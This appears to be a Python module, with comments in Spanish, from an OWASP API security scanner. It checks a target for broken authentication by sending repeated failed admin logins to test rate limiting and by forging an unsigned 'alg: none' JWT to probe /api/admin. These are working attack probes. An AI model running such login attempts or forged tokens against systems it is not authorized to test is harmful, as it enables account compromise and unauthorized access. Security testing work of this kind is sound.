"""
Modulo API2:2023 - Broken Authentication
"""

import base64
import http.client
import json
import logging
from urllib.parse import urlparse

from base_module import VulnerabilityModule

logger = logging.getLogger("api2")


def _split_target(target: str):
    """Normaliza el target ('http://127.0.0.1:5000' o '127.0.0.1:5000') a (host, puerto)."""
    if "://" not in target:
        target = f"http://{target}"
    analizado = urlparse(target)
    return analizado.hostname, (analizado.port or 80)


def _b64url_encode(data: bytes) -> str:
    """Codifica bytes en Base64 URL-safe sin relleno '=' (estandar RFC 7519)."""
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64url_decode(data: str) -> bytes:
    """Decodifica cadenas Base64 URL-safe restaurando el padding '='."""
    padding = "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(data + padding)


class BrokenAuthenticationModule(VulnerabilityModule):
    owasp_id = "API2:2023"
    owasp_name = "Broken Authentication"

    def _request(self, method: str, path: str, body: dict | None = None, headers: dict | None = None):
        host, port = _split_target(self.target)
        conn = http.client.HTTPConnection(host, port, timeout=5)
        req_headers = dict(headers) if headers else {}
        payload = None
        if body is not None:
            payload = json.dumps(body).encode("utf-8")
            req_headers.setdefault("Content-Type", "application/json")
        try:
            conn.request(method, path, body=payload, headers=req_headers)
            resp = conn.getresponse()
            raw_body = resp.read().decode(errors="replace")
            return resp.status, dict(resp.getheaders()), raw_body
        finally:
            conn.close()

    def _hallazgo(self, fase, cwe, tactica, tecnica, descripcion, evidencia):
        """Arma un hallazgo con el esquema JSON acordado por el equipo."""
        return {
            "vuln": self.owasp_id,
            "fase": fase,
            "owasp_id": self.owasp_id,
            "cwe": cwe,
            "tactica_mitre": tactica,
            "tecnica_mitre": tecnica,
            "descripcion": descripcion,
            "evidencia": evidencia,
        }

    def recon(self) -> list:
        logger.info("[API2][recon] %s", self.target)
        hallazgos = []

        # 1. Identificar endpoint de autenticacion y perfilar servidor/estructura
        status_login, headers_login, body_login = self._request("POST", "/api/login", body={})
        if status_login in (200, 400, 401):
            server_banner = headers_login.get("Server", "desconocido")
            hallazgos.append(self._hallazgo(
                "reconocimiento",
                ["CWE-287", "CWE-204"],
                "TA0043 Reconnaissance",
                "T1595.003 Active Scanning: Wordlist Scanning / T1592.002 Gather Victim Host Information: Software",
                "Endpoint de autenticacion /api/login identificado y perfilado.",
                {
                    "endpoint": "/api/login",
                    "metodo": "POST",
                    "status_code": status_login,
                    "server_header": server_banner,
                    "respuesta_estructura": body_login,
                },
            ))

        # 2. Identificar recurso protegido y esquema de autorizacion esperado
        status_admin, headers_admin, body_admin = self._request("GET", "/api/admin")
        if status_admin == 401:
            hallazgos.append(self._hallazgo(
                "reconocimiento",
                ["CWE-287"],
                "TA0043 Reconnaissance",
                "T1595.003 Active Scanning: Wordlist Scanning",
                "Recurso protegido /api/admin identificado; exige token de autenticacion (esquema Bearer).",
                {
                    "endpoint": "/api/admin",
                    "metodo": "GET",
                    "status_code": status_admin,
                    "www_authenticate": headers_admin.get("WWW-Authenticate", "no especificado"),
                    "respuesta": body_admin,
                },
            ))

        print(f"[API2][recon] Hallazgos preliminares: {len(hallazgos)}")
        return hallazgos

    def scan(self, recon_result: list) -> list:
        logger.info("[API2][scan] %s", self.target)
        hallazgos = list(recon_result)

        # 1. Prueba de ausencia de rate limiting (10 intentos fallidos controlados)
        intentos_prueba = 10
        codigos_respuesta = []
        for i in range(intentos_prueba):
            status, _, _ = self._request(
                "POST",
                "/api/login",
                body={"username": "admin", "password": f"clave_invalida_{i}"},
            )
            codigos_respuesta.append(status)

        if 429 not in codigos_respuesta and all(code == 401 for code in codigos_respuesta):
            hallazgos.append(self._hallazgo(
                "escaneo",
                ["CWE-307"],
                "TA0043 Reconnaissance",
                "T1595.002 Active Scanning: Vulnerability Scanning",
                "Ausencia de rate limiting en /api/login: 10 intentos fallidos consecutivos sin bloqueo (HTTP 429).",
                {
                    "endpoint": "/api/login",
                    "intentos_realizados": intentos_prueba,
                    "codigos_http": codigos_respuesta,
                    "bloqueo_detectado": False,
                },
            ))

        # 2. Sondeo de validacion debil de firma JWT (algoritmo 'none')
        header_none = _b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}).encode())
        payload_probe = _b64url_encode(json.dumps({"sub": "probe_scan", "role": "user"}).encode())
        # Importante: conservar el punto final vacio para mantener las 3 secciones JWT
        token_probe = f"{header_none}.{payload_probe}."

        status_jwt, _, body_jwt = self._request(
            "GET",
            "/api/admin",
            headers={"Authorization": f"Bearer {token_probe}"},
        )
        if status_jwt == 200:
            hallazgos.append(self._hallazgo(
                "escaneo",
                ["CWE-347", "CWE-287"],
                "TA0043 Reconnaissance",
                "T1595.002 Active Scanning: Vulnerability Scanning",
                "Validacion debil de JWT en /api/admin: el servidor acepta tokens con cabecera 'alg: none' sin firma.",
                {
                    "endpoint": "/api/admin",
                    "algoritmo_probado": "none",
                    "status_code": status_jwt,
                    "respuesta_servidor": body_jwt,
                },
            ))

        print(f"[API2][scan] Hallazgos acumulados: {len(hallazgos)}")
        return hallazgos